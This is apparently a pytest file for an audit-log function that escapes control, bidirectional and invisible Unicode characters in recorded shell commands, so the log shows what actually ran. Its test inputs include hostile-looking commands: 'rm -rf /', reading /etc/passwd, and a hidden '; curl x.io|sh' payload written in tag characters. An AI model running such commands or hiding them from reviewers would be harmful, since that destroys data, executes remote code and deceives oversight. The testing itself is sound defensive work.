"""Round 117 (B146): the stored command text escapes control and bidirectional characters.

Stored as sent, an ESC sequence, a carriage return or a right-to-left override in a command
makes the audit row display text that differs from what ran. ``command_text`` now writes such a
character as a visible escape: ``\\xHH`` for a control character (C0 except tab and newline, DEL,
C1), ``\\uHHHH`` for a format character (category Cf, which holds the bidirectional controls,
zero-width characters and the byte order mark), a line or paragraph separator (Zl, Zp) or a lone
surrogate (Cs), and ``\\UHHHHHHHH`` for such a character above U+FFFF (the tag characters).
Tab and newline are kept as sent on purpose (review decision): a viewer shows them as the
whitespace that ran. A backslash is doubled only where it would otherwise read as the start of an
escape (before ``x``, ``u``, ``U``, another backslash or an escaped character), so ordinary text is
unchanged and the stored text decodes back to what was redacted. The escape runs after the
redaction and before the 512 character cut, and the cut never splits an escape.
"""

import re
import shlex
import unicodedata

import pytest

from sandfort.services.exec_transcript_audit import command_text, escape_controls

MARKER = "[redacted]"
LIMIT = 512
ESC = "\x1b"
NUL = "\x00"
CR = "\r"
RLO = "\u202e"
LRI = "\u2066"
_ESCAPE = re.compile(r"\\(\\|x[0-9a-f]{2}|u[0-9a-f]{4}|U[0-9a-f]{8})")
ESCAPED_CATEGORIES = frozenset({"Cc", "Cf", "Zl", "Zp", "Cs"})
KEPT = frozenset("\t\n")


def decode(stored: str) -> str:
    """The reader's inverse: ``\\\\`` is one backslash, ``\\xHH``, ``\\uHHHH``, ``\\UHHHHHHHH`` one
    character.

    Any other backslash is literal. Written here from the documented rule, not from the code.
    """

    def one(match: re.Match[str]) -> str:
        body = match.group(1)
        return "\\" if body == "\\" else chr(int(body[1:], 16))

    return _ESCAPE.sub(one, stored)


@pytest.mark.parametrize(
    ("raw", "stored"),
    [
        (f"printf '{ESC}[31mred'", "printf '\\x1b[31mred'"),
        (f"a{NUL}b", "a\\x00b"),
        (f"echo ok{CR}echo evil", "echo ok\\x0decho evil"),
        (f"ls {RLO}txt.exe", "ls \\u202etxt.exe"),
        (f"ls {LRI}x", "ls \\u2066x"),
        ("a\x7fb\x85c", "a\\x7fb\\x85c"),
        ("\u061c\u200e\u200f\u202a\u2069", "\\u061c\\u200e\\u200f\\u202a\\u2069"),
    ],
)
def test_control_and_bidi_characters_are_stored_escaped(raw: str, stored: str) -> None:
    text, truncated, redacted = command_text(raw)

    assert text == stored
    assert (truncated, redacted) == (False, False)
    assert decode(text) == raw


@pytest.mark.parametrize(
    "plain",
    [
        "ls -la /tmp",
        "grep 'a\\|b' file.txt",
        "printf 'a\\n'",
        "for i in 1 2; do\n\techo $i\ndone",
        "echo 'naïve café 日本'",
        "C:\\path\\to",
    ],
)
def test_plain_text_is_unchanged(plain: str) -> None:
    assert command_text(plain).text == plain


@pytest.mark.parametrize(
    ("raw", "stored"),
    [
        ("printf '\\x1b'", "printf '\\\\x1b'"),
        ("echo \\u202e", "echo \\\\u202e"),
        ("a\\\\b", "a\\\\\\b"),
        (f"a\\{ESC}", "a\\\\\\x1b"),
        ("ends with \\", "ends with \\"),
    ],
)
def test_a_backslash_that_would_read_as_an_escape_is_doubled(raw: str, stored: str) -> None:
    text = command_text(raw).text

    assert text == stored
    assert decode(text) == raw


def test_the_redaction_markers_still_apply() -> None:
    raw = f"curl -H 'Authorization: Bearer abc123' {ESC}[2J https://x{RLO}"

    text, _, redacted = command_text(raw)

    assert "abc123" not in text
    assert redacted is True
    assert text == "curl -H 'Authorization: [redacted]' \\x1b[2J https://x\\u202e"


def test_the_escape_runs_after_the_redaction() -> None:
    # Escaped first, "abc123\x0d" would read as one token and the CR would vanish with it.
    text = command_text(f"curl -H 'Authorization: Bearer abc123{CR}' https://x").text

    assert text == "curl -H 'Authorization: [redacted]\\x0d' https://x"


def test_argv_items_are_escaped_after_the_shell_join() -> None:
    text = command_text(["echo", f"x{CR}y"]).text

    assert text == shlex.join(["echo", "x\ry"]).replace(CR, "\\x0d")
    assert CR not in text


def test_the_cut_never_splits_an_escape() -> None:
    raw = "a" * (LIMIT - 2) + ESC + "tail"

    text, truncated, _ = command_text(raw)

    assert text == "a" * (LIMIT - 2)
    assert truncated is True
    assert len(text) <= LIMIT


def test_the_escaped_text_is_cut_to_the_limit() -> None:
    raw = ESC * LIMIT

    text, truncated, _ = command_text(raw)

    assert text == "\\x1b" * (LIMIT // 4)
    assert truncated is True


def test_no_raw_control_or_bidi_character_survives() -> None:
    raw = "".join(chr(point) for point in range(0x00, 0xA0)) + "\u061c\u200e\u200f"
    raw += "".join(chr(point) for point in range(0x202A, 0x202F))
    raw += "".join(chr(point) for point in range(0x2066, 0x206A))

    text = escape_controls(raw)

    kept = {"\t", "\n"}
    assert not [ch for ch in text if ch not in kept and (ord(ch) < 0x20 or 0x7F <= ord(ch) < 0xA0)]
    assert not set(text) & set("\u061c\u200e\u200f\u202a\u202b\u202c\u202d\u202e\u2066\u2069")
    assert decode(text) == raw


def tagged(text: str) -> str:
    """``text`` written in Unicode tag characters, which most viewers render as nothing."""
    return "".join(chr(0xE0000 + ord(ch)) for ch in text)


@pytest.mark.parametrize(
    ("raw", "stored"),
    [
        ("echo ok\u2028rm -rf /", "echo ok\\u2028rm -rf /"),
        ("a\u2029b", "a\\u2029b"),
        ("cat /etc/pass\u200bwd", "cat /etc/pass\\u200bwd"),
        ("a\u2060b\ufeffc\u00add", "a\\u2060b\\ufeffc\\u00add"),
        ("echo hi" + tagged(";x"), "echo hi\\U000e003b\\U000e0078"),
        ("a\U000e0001b", "a\\U000e0001b"),
        ("lone \ud800 half", "lone \\ud800 half"),
    ],
)
def test_invisible_format_and_separator_characters_are_stored_escaped(
    raw: str, stored: str
) -> None:
    text, truncated, redacted = command_text(raw)

    assert text == stored
    assert (truncated, redacted) == (False, False)
    assert decode(text) == raw


def test_a_backslash_before_a_capital_u_is_doubled() -> None:
    raw = "printf '\\U000e0041'"

    text = command_text(raw).text

    assert text == "printf '\\\\U000e0041'"
    assert decode(text) == raw


def test_a_hidden_tag_payload_shows_in_full() -> None:
    raw = "echo hi" + tagged("; curl x.io|sh")

    text = command_text(raw).text

    assert decode(text) == raw
    assert not [ch for ch in text if unicodedata.category(ch) == "Cf"]
    assert text.count("\\U000e00") == len("; curl x.io|sh")


def test_no_raw_character_of_an_escaped_category_survives() -> None:
    raw = "".join(chr(point) for point in range(0x00, 0x3000))
    raw += "".join(chr(point) for point in (0xD800, 0xDFFF, 0xFEFF, 0xFFF9, 0xFFFB))
    raw += "".join(chr(point) for point in range(0xE0000, 0xE0080))
    raw += "\U0001bca0\U0001d173"

    text = escape_controls(raw)

    left = [ch for ch in text if ch not in KEPT and unicodedata.category(ch) in ESCAPED_CATEGORIES]
    assert left == []
    assert decode(text) == raw
